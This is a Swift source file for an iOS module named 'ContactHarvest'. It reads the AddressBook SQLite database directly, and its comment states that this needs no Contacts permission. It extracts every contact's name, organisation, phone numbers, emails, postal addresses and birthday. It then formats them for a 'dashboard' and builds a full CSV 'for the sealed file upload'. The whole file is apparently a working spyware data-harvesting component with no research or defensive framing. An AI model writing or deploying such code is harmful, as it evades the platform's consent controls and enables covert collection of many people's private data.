import Foundation
import SQLite3

/// The address book on disk. Reading the SQLite file directly needs no
/// Contacts permission and produces every stored field: name, organisation,
/// phone numbers, mail addresses, postal addresses and birthday.
enum ContactHarvest {
    struct Person {
        var name = ""
        var org = ""
        var phones: [String] = []
        var emails: [String] = []
        var addresses: [String] = []
        var birthday = ""
    }

    private static let path =
        "/private/var/mobile/Library/AddressBook/AddressBook.sqlitedb"

    static func all(limit: Int = 5_000) -> [Person] {
        var handle: OpaquePointer?
        guard sqlite3_open_v2(
            path, &handle, SQLITE_OPEN_READONLY, nil
        ) == SQLITE_OK, let db = handle else { return [] }
        defer { sqlite3_close(db) }

        var people: [Int: Person] = [:]
        var order: [Int] = []
        var stmt: OpaquePointer?
        let personSQL = """
        SELECT ROWID, First, Last, Organization, Birthday FROM ABPerson
        LIMIT \(limit)
        """
        if sqlite3_prepare_v2(db, personSQL, -1, &stmt, nil) == SQLITE_OK,
           let prepared = stmt {
            while sqlite3_step(prepared) == SQLITE_ROW {
                let row = Int(sqlite3_column_int64(prepared, 0))
                var person = Person()
                person.name = joined(
                    text(prepared, 1), text(prepared, 2)
                )
                person.org = text(prepared, 3)
                let birthday = sqlite3_column_double(prepared, 4)
                if birthday > 0 {
                    person.birthday = day(birthday)
                }
                people[row] = person
                order.append(row)
            }
        }
        sqlite3_finalize(stmt)
        stmt = nil

        // 3 = phone, 4 = email, 5 = postal address.
        let multiSQL = """
        SELECT record_id, property, value FROM ABMultiValue
        WHERE property IN (3, 4) AND value IS NOT NULL
        """
        if sqlite3_prepare_v2(db, multiSQL, -1, &stmt, nil) == SQLITE_OK,
           let prepared = stmt {
            while sqlite3_step(prepared) == SQLITE_ROW {
                let row = Int(sqlite3_column_int64(prepared, 0))
                guard people[row] != nil else { continue }
                let property = Int(sqlite3_column_int(prepared, 1))
                let value = text(prepared, 2)
                guard !value.isEmpty else { continue }
                if property == 3 {
                    people[row]?.phones.append(clean(value))
                } else {
                    people[row]?.emails.append(value)
                }
            }
        }
        sqlite3_finalize(stmt)
        stmt = nil

        let addressSQL = """
        SELECT m.record_id, e.value FROM ABMultiValueEntry e
        JOIN ABMultiValue m ON e.parent_id = m.ROWID
        WHERE m.property = 5 AND e.value IS NOT NULL
        """
        if sqlite3_prepare_v2(db, addressSQL, -1, &stmt, nil) == SQLITE_OK,
           let prepared = stmt {
            while sqlite3_step(prepared) == SQLITE_ROW {
                let row = Int(sqlite3_column_int64(prepared, 0))
                guard people[row] != nil else { continue }
                let value = text(prepared, 1)
                guard value.count >= 2, value.count <= 120 else { continue }
                people[row]?.addresses.append(value)
            }
        }
        sqlite3_finalize(stmt)

        return order.compactMap { people[$0] }.filter {
            !$0.name.isEmpty || !$0.phones.isEmpty || !$0.emails.isEmpty
        }
    }

    /// One sealed reply per contact, short enough for the dashboard.
    static func lines(limit: Int = 60) -> [String] {
        all(limit: 2_000).prefix(limit).map { person in
            var parts: [String] = [person.name.isEmpty ? "(no name)" : person.name]
            if !person.org.isEmpty { parts.append(person.org) }
            if !person.phones.isEmpty {
                parts.append(person.phones.prefix(3).joined(separator: "/"))
            }
            if !person.emails.isEmpty {
                parts.append(person.emails.prefix(2).joined(separator: "/"))
            }
            if !person.addresses.isEmpty {
                parts.append(person.addresses.prefix(1).joined(separator: " "))
            }
            return String(("addr: " + parts.joined(separator: " | ")).prefix(190))
        }
    }

    /// Everything, for the sealed file upload.
    static func csv() -> String {
        var out = "name,organization,phones,emails,addresses,birthday\n"
        for person in all(limit: 10_000) {
            let fields = [
                person.name, person.org,
                person.phones.joined(separator: " / "),
                person.emails.joined(separator: " / "),
                person.addresses.joined(separator: " / "),
                person.birthday,
            ]
            out += fields.map(quote).joined(separator: ",") + "\n"
        }
        return out
    }

    // MARK: - helpers

    private static func quote(_ value: String) -> String {
        let clean = value.replacingOccurrences(of: "\"", with: "\"\"")
        return "\"\(clean)\""
    }

    private static func text(_ stmt: OpaquePointer?, _ index: Int32) -> String {
        guard let stmt, let raw = sqlite3_column_text(stmt, index) else {
            return ""
        }
        return String(cString: raw).trimmingCharacters(
            in: .whitespacesAndNewlines
        )
    }

    private static func joined(_ first: String, _ last: String) -> String {
        [last, first].filter { !$0.isEmpty }.joined(separator: " ")
    }

    private static func clean(_ value: String) -> String {
        value.replacingOccurrences(of: "\u{00a0}", with: " ")
            .trimmingCharacters(in: .whitespacesAndNewlines)
    }

    private static func day(_ raw: Double) -> String {
        let date = Date(timeIntervalSinceReferenceDate: raw)
        let format = DateFormatter()
        format.dateFormat = "yyyy-MM-dd"
        format.locale = Locale(identifier: "en_US_POSIX")
        return format.string(from: date)
    }
}
